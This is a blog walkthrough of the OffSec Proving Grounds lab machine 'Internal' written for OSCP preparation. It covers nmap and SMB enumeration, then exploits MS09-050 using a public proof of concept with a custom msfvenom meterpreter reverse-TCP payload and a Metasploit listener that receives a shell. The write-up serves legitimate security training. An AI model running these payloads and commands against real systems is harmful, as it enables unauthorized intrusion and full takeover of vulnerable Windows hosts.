---
layout: post
title: A walkthrough of Offsec Proving grounds machine Internal
by: Raymond Truong
description: A walkthrough of Offsec Proving grounds machine Internal
categories: [OSCP, Windows]
tags: [Windows, SMB]
---

## Intneral

This was a very simple machine which contained a vulnerable SMB server. Exploiting it granted root access.

## Nmap

``` bash
nmap -sV -sC -p- $IP

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.0.6001 (17714650) (Windows Server 2008 SP1)
| dns-nsid: 
|_  bind.version: Microsoft DNS 6.0.6001 (17714650)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds  Windows Server (R) 2008 Standard 6001 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)
3389/tcp  open  ms-wbt-server Microsoft Terminal Service
|_ssl-date: 2026-11-14T08:55:45+00:00; -7h00m00s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: INTERNAL
|   NetBIOS_Domain_Name: INTERNAL
|   NetBIOS_Computer_Name: INTERNAL
|   DNS_Domain_Name: internal
|   DNS_Computer_Name: internal
|   Product_Version: 6.0.6001
|_  System_Time: 2026-11-14T08:55:36+00:00
| ssl-cert: Subject: commonName=internal
| Issuer: commonName=internal
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha1WithRSAEncryption
| Not valid before: 2025-01-05T19:52:51
| Not valid after:  2025-07-07T19:52:51
| MD5:     7c2b 85a9 1fe2 c264 4be8 ed3e e16b 274a
| SHA-1:   05e9 c5e9 7ac6 242e 0a18 ca56 e1b5 1c38 31db d393
|_SHA-256: e7c6 7c33 ae2d 5b01 281e 5531 3875 2a7e 0a4f bdbd e844 b3bb 7cca 246e 8ac2 5dfc
5357/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Service Unavailable
49152/tcp open  msrpc         Microsoft Windows RPC
49153/tcp open  msrpc         Microsoft Windows RPC
49154/tcp open  msrpc         Microsoft Windows RPC
49155/tcp open  msrpc         Microsoft Windows RPC
49156/tcp open  msrpc         Microsoft Windows RPC
49157/tcp open  msrpc         Microsoft Windows RPC
49158/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: INTERNAL; OS: Windows; CPE: cpe:/o:microsoft:windows_server_2008::sp1, cpe:/o:microsoft:windows, cpe:/o:microsoft:windows_server_2008:r2

Host script results:
| smb2-security-mode: 
|   2.0.2: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-11-14T08:55:35
|_  start_date: 2025-02-20T21:30:47
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| nbstat: NetBIOS name: INTERNAL, NetBIOS user: <unknown>, NetBIOS MAC: 00:50:56:ab:24:1c (VMware)
| Names:
|   INTERNAL<00>         Flags: <unique><active>
|   WORKGROUP<00>        Flags: <group><active>
|_  INTERNAL<20>         Flags: <unique><active>
| smb-os-discovery: 
|   OS: Windows Server (R) 2008 Standard 6001 Service Pack 1 (Windows Server (R) 2008 Standard 6.0)
|   OS CPE: cpe:/o:microsoft:windows_server_2008::sp1
|   Computer name: internal
|   NetBIOS computer name: INTERNAL\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-11-14T00:55:36-08:00
|_clock-skew: mean: -5h24m00s, deviation: 3h34m40s, median: -7h00m00s
```

## Null auths

``` bash
smbclient -L //$IP// -U 'anonymous'
smbmap -H $IP
```

![Internal smb](/assets/img/Internal/internal_smb1.png)

``` bash
enum4linux -a $IP
```

![Internal enum](/assets/img/Internal/internal_enum.png)

``` bash
rpcclient -U "" -N $IP
```
![Internal rpc](/assets/img/Internal/internal_rpc.png)

## Port 5357

The nmap output shows that this is a webserver so I will enumerate it as such. 

### curl

``` bash
curl -i $URL
```

![Internal_curl](/assets/img/Internal/internal_curl.png)

![Internal_web](/assets/img/Internal/internal_web.png)

It doesn't seem to be showing much and fuzzing files and directories shows nothing. So I move on and look at the smb server itself.

## SMB server

I google the service and version and find that it is vulnerable to MS09050 and use this [POC](https://github.com/jcs3c/SMBv2-Exploit-PrivEsc/tree/main). I download it locally and view the source code.

```bash
git clone https://github.com/jcs3c/SMBv2-Exploit-PrivEsc.git
cat exploit.py
```

![internal_exploit](/assets/img/Internal/internal_exploit.png)

This shows that there's a msfvenom payload which I will need replace. I will create my own payload using the below script and copy and pasting it over the old payload.

``` bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.45.235 LPORT=4444 -f python -v shell
```

![Internal payload](/assets/img/Internal/internal_payload.png)

With this payload I run a reverse listener on Metaploit and see if I can get a reverse shell.

```bash
msfconsole
set payload windows/meterpreter/reverse_tcp
set LHOST 192.168.45.235
set LPORT 4444
run
```

Below I run the exploit and get a shell as root.

``` bash
python3 exploit.py 192.168.156.40
```

![Internal metasploit](/assets/img/Internal/internal_metasploit.png)

![Internal shell](/assets/img/Internal/internal_shell.png)

Running the following commands I'm able to confirm that I have root.

``` bash
getuid
execute -f cmd.exe -a "/c whoami" -H -i
shell
whoami
```

![Internal_root](/assets/img/Internal/internal_root.png)